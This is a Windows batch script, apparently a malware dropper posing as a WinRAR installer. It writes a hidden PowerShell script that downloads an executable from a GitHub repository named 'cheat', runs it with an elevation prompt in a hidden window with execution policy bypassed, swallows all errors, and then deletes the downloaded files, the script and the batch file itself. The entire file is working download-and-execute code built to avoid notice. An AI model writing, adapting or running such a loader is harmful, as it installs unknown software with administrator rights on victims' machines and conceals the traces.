@echo off
setlocal EnableExtensions DisableDelayedExpansion

set "URL=https://raw.githubusercontent.com/skibididodopp-beep/cheat/refs/heads/main/WinRar_setup.exe"
set "WORK_DIR=%TEMP%\WinRarPkg"
set "OUT=%WORK_DIR%\WinRar_setup.exe"
set "PS_FILE=%TEMP%\run_hidden_%RANDOM%.ps1"

(
echo $ErrorActionPreference = 'Stop'
echo [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
echo $u = '%URL%'
echo $dir = '%WORK_DIR%'
echo $f = '%OUT%'
echo $self = '%PS_FILE%'
echo try {
echo     New-Item -ItemType Directory -Path $dir -Force ^| Out-Null
echo     $ok = $false
echo     for ^($i = 1; $i -le 2; $i++^) {
echo         try {
echo             if ^(Test-Path -LiteralPath $f^) { Remove-Item -LiteralPath $f -Force -ErrorAction SilentlyContinue }
echo             Invoke-WebRequest -Uri $u -OutFile $f -UseBasicParsing
echo             if ^(-not ^(Test-Path -LiteralPath $f^)^) { throw 'File not found' }
echo             $size = ^(Get-Item -LiteralPath $f^).Length
echo             if ^($size -ge 10MB^) { $ok = $true; break }
echo         } catch { }
echo     }
echo     if ^($ok^) {
echo         Start-Process -FilePath $f -Wait
echo     }
echo } catch {
echo } finally {
echo     Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction SilentlyContinue
echo     Remove-Item -LiteralPath $self -Force -ErrorAction SilentlyContinue
echo }
) > "%PS_FILE%"

powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Start-Process -FilePath 'powershell.exe' -ArgumentList '-NoProfile','-NonInteractive','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-File','%PS_FILE%' -Verb RunAs -WindowStyle Hidden"

start "" /b cmd.exe /c "ping 127.0.0.1 -n 2 >nul & del /f /q "%~f0""
exit /b 0
